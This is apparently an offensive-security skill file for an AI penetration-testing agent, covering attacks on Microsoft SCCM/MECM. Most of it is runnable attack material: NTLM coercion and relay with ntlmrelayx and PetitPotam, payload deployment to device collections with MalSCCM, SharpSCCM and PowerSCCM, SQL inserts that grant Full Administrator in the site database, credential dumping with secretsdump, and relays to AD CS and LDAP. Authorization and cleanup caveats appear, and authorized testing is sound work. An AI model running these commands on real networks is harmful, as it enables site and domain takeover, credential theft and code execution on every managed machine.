# SCCM/MECM — Deployment Abuse, Site Takeover & Client-Side Elevation

Before anything beyond read-only enumeration or credential extraction: confirm authorization and a
defined blast-radius boundary (a specific collection, never "all systems"); each deployment, push or
takeover step is a `state-change` gate (`rules/core.md` §2) with its fixture and cleanup recorded.
Scope and sign-off: `skill_load('sccm-methodology')`.

### Client Push Account Coercion & Relay

Client push installation (the default, least-secure deployment method) uses
service accounts with **local administrator rights** on every asset in
their target group — sometimes over-privileged into Domain Admins outright.
A compromised client can coerce that account's authentication.

```powershell
# Passive: wait for a real push installation and capture it
Inveigh.exe

# Active coercion — requires read of the caveat below first
SharpSCCM.exe invoke client-push -t $TARGET --as-admin   # if you're already MP admin
SharpSCCM.exe invoke client-push -t $TARGET               # if not
```

```bash
# Relay instead of just capturing
ntlmrelayx.py -ts -t 10.250.2.179 <SMB_RECEIVER> <SOCKS>
```

Forceful coercion leaves traces in the SCCM environment and can disrupt
legitimate deployment state — flag before running, and if run without
`--as-admin`, note the attacker device name (`-t $TARGET`) for the SCCM
admin to clean up afterward.

### Application & Script Deployment Abuse — Lateral Movement

With site-server admin (or sufficient WMI rights), applications/scripts push to arbitrary
collections — code execution on every machine in the collection, on demand.

```powershell
# MalSCCM — end-to-end: create group, add targets, create app pointing at a
# world-readable share, deploy, force checkin, cleanup
MalSCCM.exe inspect /all
MalSCCM.exe group /create /groupname:TargetGroup /grouptype:device
MalSCCM.exe group /addhost /groupname:TargetGroup /host:WIN2016-SQL
MalSCCM.exe app /create /name:demoapp /uncpath:"\\BLORE-SCCM\SCCMContentLib$\localthread.exe"
MalSCCM.exe app /deploy /name:demoapp /groupname:TargetGroup /assignmentname:demodeployment
MalSCCM.exe checkin /groupname:TargetGroup
# cleanup
MalSCCM.exe app /cleanup /name:demoapp
MalSCCM.exe group /delete /groupname:TargetGroup
```

`SharpSCCM` also has a "coerce instead of deploy" mode — point a UNC path at a relay listener,
capturing/relaying the target's NTLM auth instead of running a payload:

```powershell
# Confirm your own admin scope first
SharpSCCM.exe get class-instances SMS_Admin -p CategoryNames -p CollectionNames -p LogonName -p RoleNames

# Find the target (by primary user or raw device query)
SharpSCCM.exe get primary-users -u Frank.Zapper
SharpSCCM.exe get devices -w "Active=1 and Client=1"

# Direct command execution
SharpSCCM.exe exec -d WS01 -p "C:\Windows\System32\ping 10.10.10.10" -s --debug

# Coercion mode — captures the resource's own auth instead of shipping code
SharpSCCM.exe exec -rid $RESOURCE_ID -r $TARGET
```
```bash
ntlmrelayx.py -ts -t 10.250.2.179 <SMB_RECEIVER> <SOCKS>
```

`PowerSCCM` gives the same flow over WMI where sufficient WMI rights (short
of full site-server admin) are available:

```powershell
Find-SccmSiteCode -ComputerName SCCMServer
New-SccmSession -ComputerName SCCMServer -SiteCode $SITE_CODE -ConnectionType WMI
Get-SccmSession | Get-SccmComputer
Get-SccmSession | New-SccmCollection -CollectionName "collection" -CollectionType "Device"
Get-SccmSession | Add-SccmDeviceToCollection -ComputerNameToAdd "target" -CollectionName "collection"
Get-SccmSession | New-SccmApplication -ApplicationName "evilApp" -PowerShellB64 $BASE64_PAYLOAD
Get-SccmSession | New-SccmApplicationDeployment -ApplicationName "evilApp" -AssignmentName "assig" -CollectionName "collection"
Get-SccmSession | Invoke-SCCMDeviceCheckin -CollectionName "collection"
```

### AdminService API & CMPivot Abuse

With SCCM administrative rights, the AdminService REST API (exposed by the
SMS Provider) drives the same CMPivot queries the console uses — situational
awareness and light postex without touching CMPivot's UI. sccmhunter wraps
this into an interactive shell:

```bash
/opt/tools/sccmhunter/venv/bin/python3 /opt/tools/sccmhunter/sccmhunter.py admin -u "$USER" -p "$PASSWORD" -ip "site_server_IP"   # interactive shell: run it in a session
# () C:\ >> help
#   Database:  get_collection get_device get_lastlogon get_puser get_user
#   PostEx:    add_admin backdoor backup delete_admin restore script
#   SitAwareness: administrators console_users ipconfig osinfo sessions
#                 cat disk list_disk ps shares cd environment ls services software
```

```powershell
SharpSCCM.exe get resource-id -d "COMPUTER"
SharpSCCM.exe invoke admin-service -r $RESOURCE_ID -q "Administrators" -j
SharpSCCM.exe invoke admin-service -r $RESOURCE_ID -q "InstalledSoftware" -j
```

**COERCE-1 — CMPivot coercion** (MCM). Prereq: CMPivot run permission on the
collection plus read on Devices/Collections/Inventory. A CMPivot query that
references a UNC path makes the target client's SYSTEM authenticate to it:

```powershell
SharpSCCM.exe invoke admin-service -r $RESOURCE_ID -q "FileContent('\\\\<ATTACKER_HOST>\\share')" -d 3
```

```bash
ntlmrelayx.py -t 'http://<CA_FQDN>/certsrv/certrqus.asp' --adcs --template Machine <SMB_RECEIVER> <SOCKS>
```

The relayed client auth becomes a machine certificate (ESC8 prereq —
`skill_ref('adcs-methodology', 'adcs-relay-forgery')`), i.e. takeover of that machine object. Cleanup:
relay-side only; revoke the issued certificate.

SCCM 2509+ rejects NTLM authentication at the AdminService,
closing the relay path below — if a relay attempt against it
fails, that's likely why; authenticated abuse with already-held admin
credentials is unaffected.

### Site & Hierarchy Takeover via NTLM Relay

The site server's machine account is by design local admin on the site DB server and every SMS
Provider — coercing and relaying its auth (or a passive site server's, itself admin on the active
server for HA) converts NTLM relay directly into site compromise.

**Relay to the site database (MSSQL or SMB)** — grant the relayed session the `Full Administrator`
SCCM role directly in the DB.

Check both doors first: since current branch 2409, setup supports Extended Protection on the site database, which
refuses the MSSQL relay (`skill_ref('internal-methodology', 'databases-mssql')`, Check Extended Protection),
and a database host that requires SMB signing refuses the SMB one (`nxc smb <host>` shows `signing:True`;
Server 2025 requires signing by default only as a client, so read the target, do not infer it from the build).

```bash
# 1. Resolve the target user's SID (hex form needed for the SQL insert)
lookupsid.py "$DOMAIN"/"$USERNAME":"$PASSWORD"@"$TARGET_IP"
# or, from a Windows client as the target user (no admin needed):
# SharpSCCM.exe get user-sid

# 2. Stand up the relay against the site DB
ntlmrelayx.py -t "mssql://siteDatabase.$DOMAIN" <SMB_RECEIVER> <SOCKS>    # relays to MSSQL, 1433/tcp
ntlmrelayx.py -t "siteDatabase.$DOMAIN" <SMB_RECEIVER> <SOCKS>            # relays to SMB, 445/tcp — needs admin on target, SMB signing not required

# 3. Coerce the site server's authentication into the relay — via forced
#    client push (SCCM-native) or any generic coercion primitive
SharpSCCM.exe invoke client-push -mp "SCCM-Server" -sc "$SITE_CODE" -t "attacker.$DOMAIN"
# or PetitPotam / PrinterBug / DFSCoerce / ShadowCoerce against the site server

# 4. Through the resulting SOCKS proxy (proxychains config: skill_ref('ad-methodology', 'relay-lateral-movement') § Listener Ports), open a SQL console and self-promote
proxychains4 -q -f /workspace/tmp/relay-socks.conf mssqlclient.py "DOMAIN/SCCM-Server$"@"siteDatabase.$DOMAIN" -windows-auth
```
```sql
USE CM_<site_code>;
INSERT INTO RBAC_Admins (AdminSID,LogonName,IsGroup,IsDeleted,CreatedBy,CreatedDate,ModifiedBy,ModifiedDate,SourceSite)
  VALUES (<SID_in_hex>,'DOMAIN\user',0,0,'','','','','<site_code>');
SELECT AdminID,LogonName FROM RBAC_Admins;
INSERT INTO RBAC_ExtendedPermissions (AdminID,RoleID,ScopeID,ScopeTypeID) VALUES (<AdminID>,'SMS0001R','SMS00ALL','29');
INSERT INTO RBAC_ExtendedPermissions (AdminID,RoleID,ScopeID,ScopeTypeID) VALUES (<AdminID>,'SMS0001R','SMS00001','1');
INSERT INTO RBAC_ExtendedPermissions (AdminID,RoleID,ScopeID,ScopeTypeID) VALUES (<AdminID>,'SMS0001R','SMS00004','1');
```

Where the site database and site server share a host (server site is
sysadmin of the database), a relay straight to SMB on the DB host yields
local-admin execution directly:

```bash
ntlmrelayx.py -t 192.168.33.12 <SMB_RECEIVER> <SOCKS>
/opt/tools/PetitPotam/venv/bin/python3 /opt/tools/PetitPotam/PetitPotam.py -d sccm.lab -u sccm-naa -p 123456789 192.168.33.1 192.168.33.11   # or any coercion; listener = the pivot or the pod's booked 445 (skill_ref('ad-methodology', 'relay-lateral-movement') § Listener Ports)
proxychains4 -q -f /workspace/tmp/relay-socks.conf smbexec.py -no-pass SCCMLAB/'MECM$'@192.168.33.12
proxychains4 -q -f /workspace/tmp/relay-socks.conf secretsdump.py -no-pass SCCMLAB/'MECM$'@192.168.33.12
```

**Relay to the AdminService HTTP API** directly grants an SCCM admin role
via the REST API instead of raw SQL (blocked on 2509+, see above). The installed sccmhunter
does it (`relay`, "SCCM TAKEOVER-5"; its SMB receiver takes `-i`/`-p`, default 0.0.0.0:445):
where the victim reaches the pod directly, book 445 and bind the address it dials
(`-i $ATTACKER_IP -p 445`); behind a pivot, bind loopback on a booked port (`-i 127.0.0.1 -p
<SMB_PORT>`). The installed ntlmrelayx has no `--adminservice` (check `-h`), so that form needs
the SCCM relay fork of ntlmrelayx (operator-provisioned):

```bash
# direct: book 445
/opt/tools/sccmhunter/venv/bin/python3 /opt/tools/sccmhunter/sccmhunter.py relay -t "smsprovider.$DOMAIN" \
  -tu "$DOMAIN\\$USER" -ts $OBJECTSID -i $ATTACKER_IP -p 445
# behind a pivot: loopback on a booked port (skill_ref('ad-methodology', 'relay-lateral-movement') § Listener Ports)
/opt/tools/sccmhunter/venv/bin/python3 /opt/tools/sccmhunter/sccmhunter.py relay -t "smsprovider.$DOMAIN" \
  -tu "$DOMAIN\\$USER" -ts $OBJECTSID -i 127.0.0.1 -p <SMB_PORT>
# fork-only form:
ntlmrelayx.py -t "https://smsprovider.$DOMAIN/AdminService/wmi/SMS_Admin" <SMB_RECEIVER> \
  --adminservice --logonname "$DOMAIN\\$USER" --displayname "$DOMAIN\\$USER" --objectsid $OBJECTSID
```

**Passive → active site server (HA setups)** — dump the passive server's
local secrets once relayed onto the active server as admin, then use its
machine credentials (member of `SMS Admins`) to add a new SCCM admin:

```bash
ntlmrelayx.py -t $ACTIVE_SERVER.$DOMAIN <SMB_RECEIVER> <SOCKS>
# coerce the passive server's auth (PetitPotam/PrinterBug/etc.)
proxychains4 -q -f /workspace/tmp/relay-socks.conf secretsdump.py "$DOMAIN/$PASSIVE_SERVER\$@$ACTIVE_SERVER.$DOMAIN"
/opt/tools/sccmhunter/venv/bin/python3 /opt/tools/sccmhunter/sccmhunter.py admin -u "$ACTIVE_SERVER\$" -p "$LMHASH:$NTHASH" -ip $SMS_PROVIDER_IP
# () (C:\) >> add_admin controlledUser
```

**Automatic client push authentication as a relay trigger** — where
site-wide automatic client push and automatic device approval are both
enabled with NTLM fallback, invoking client push against a listener
is enough on its own:

```powershell
SharpSCCM.exe invoke client-push -t 192.168.1.50
```
```bash
ntlmrelayx.py -t mssql01.lab.lan <SMB_RECEIVER>
```

**Hierarchy takeover** — a role granted on one primary site (e.g. `Full Administrator`) propagates
to every site in the hierarchy via the CAS: no security boundary between sites once one is taken
over.
**TAKEOVER-3 — relay to AD CS** (MCM). Prereq: CA Web Enrollment (`/certsrv`)
or CES reachable over HTTPS with a relay-vulnerable template (ESC8 —
`skill_ref('adcs-methodology', 'adcs-relay-forgery')`). Coerce the site server / SMS provider / passive server /
site DB (any primitive from `skill_ref('ad-methodology', 'relay-lateral-movement')` § Coercion primitives)
into a relay targeting the CA:

```bash
ntlmrelayx.py -t 'http://<CA_FQDN>/certsrv/certrqus.asp' --adcs --template Machine <SMB_RECEIVER> <SOCKS>
```

Proof: a certificate issued for the coerced machine account — use it with
`certipy auth` / `gettgtpkinit.py`, then sccmhunter `add_admin`. Cleanup:
revoke the issued cert; the template misconfig is the finding.

**TAKEOVER-4 — CAS → child primary** (MCM). The CAS machine account is local
admin on its origin primary site. Coerce `CAS$` and relay to SMB (or
AdminService) on the child primary:

```bash
ntlmrelayx.py -t <CHILD_PRIMARY.$DOMAIN> <SMB_RECEIVER> <SOCKS>
ntlmrelayx.py -t 'https://<CHILD_PRIMARY>/AdminService/wmi/SMS_Admin' --adminservice --logonname "$DOMAIN\\$USER" --objectsid $SID <SMB_RECEIVER>   # fork form, as TAKEOVER-5
```

Proof: the relayed `CAS$` lands as local admin on the child primary
(`smbexec.py` through the SOCKS session, or the RBAC insert as above).
Cleanup: remove any RBAC rows added.

**TAKEOVER-6 — relay to SMB on a remote SMS Provider** (MCM). Coerce the active
or passive site server and relay to SMB on a *different* host running the SMS
Provider role (HA setups); SYSTEM on the provider then reaches the site DB
through WMI:

```bash
ntlmrelayx.py -t <SMS_PROVIDER.$DOMAIN> <SMB_RECEIVER> <SOCKS>
proxychains4 -q -f /workspace/tmp/relay-socks.conf smbexec.py -no-pass "$DOMAIN/SITESERVER$@<SMS_PROVIDER>"
/opt/tools/sccmhunter/venv/bin/python3 /opt/tools/sccmhunter/sccmhunter.py admin -u "$DOMAIN/SMS_PROVIDER\$" -p "$LM:$NT" -ip <PROVIDER_IP>
# () C:\ >> add_admin controlledUser
```

Cleanup: `delete_admin` / remove the RBAC rows.

**TAKEOVER-8 — relay to LDAP on a DC** (MCM). Coerce any site system and relay
its machine authentication to LDAP(S) on a DC; impacket's LDAP attack then
writes RBCD (`--delegate-access`), adds a computer (`--add-computer`), or
escalates a user (`--escalate-user`) as the relayed account — the relay-to-LDAP
decision tree is `skill_ref('ad-methodology', 'relay-ntlm')` § NTLM relay:

```bash
ntlmrelayx.py -t ldap://$DC_HOST --delegate-access <SMB_RECEIVER> <SOCKS>
```

Proof: S4U/PKINIT authentication as the site server's machine account without
holding its credential. Cleanup: clear
`msDS-AllowedToActOnBehalfOfOtherIdentity` / remove the key credential on the
relayed account.

**TAKEOVER-9 — linked server from a third-party SQL Server** (MCM).
Prereq: a foothold on a *non-SCCM* SQL Server with a linked server to the site DB holding a stored
`sysadmin` remote credential (SCCM's own CAS↔primary links use `uses_self_credential` and are not
this pattern). Enumerate links, run T-SQL on the site DB through the hop, and do the same
`RBAC_Admins`/`RBAC_ExtendedPermissions` insert as the site-database relay above (TAKEOVER-1):

```bash
SQLRecon.exe /a:WinToken /h:<THIRDPARTY_SQL> /m:Links
mssqlclient.py "$DOMAIN/$USER:$PASSWORD@<THIRDPARTY_SQL>"
# in the SQL console:  EXEC ('SELECT name FROM sys.databases') AT [SCCMSITEDB];
# then the TAKEOVER-1 RBAC inserts executed AT [SCCMSITEDB]
```

Proof: `EXECUTE AT` returns site-DB data and `SELECT AdminID,LogonName FROM
RBAC_Admins` shows the added row. Cleanup: `DELETE` the inserted RBAC rows;
the linked server itself is pre-existing client config — report it, its
removal is a destructive-gate ask, not yours.

Client-side elevation and persistence (CcmExec session-hijack, writable `ccmcache`, exposed HTTP
surface): `skill_ref('sccm-methodology', 'sccm-client-persistence')`.
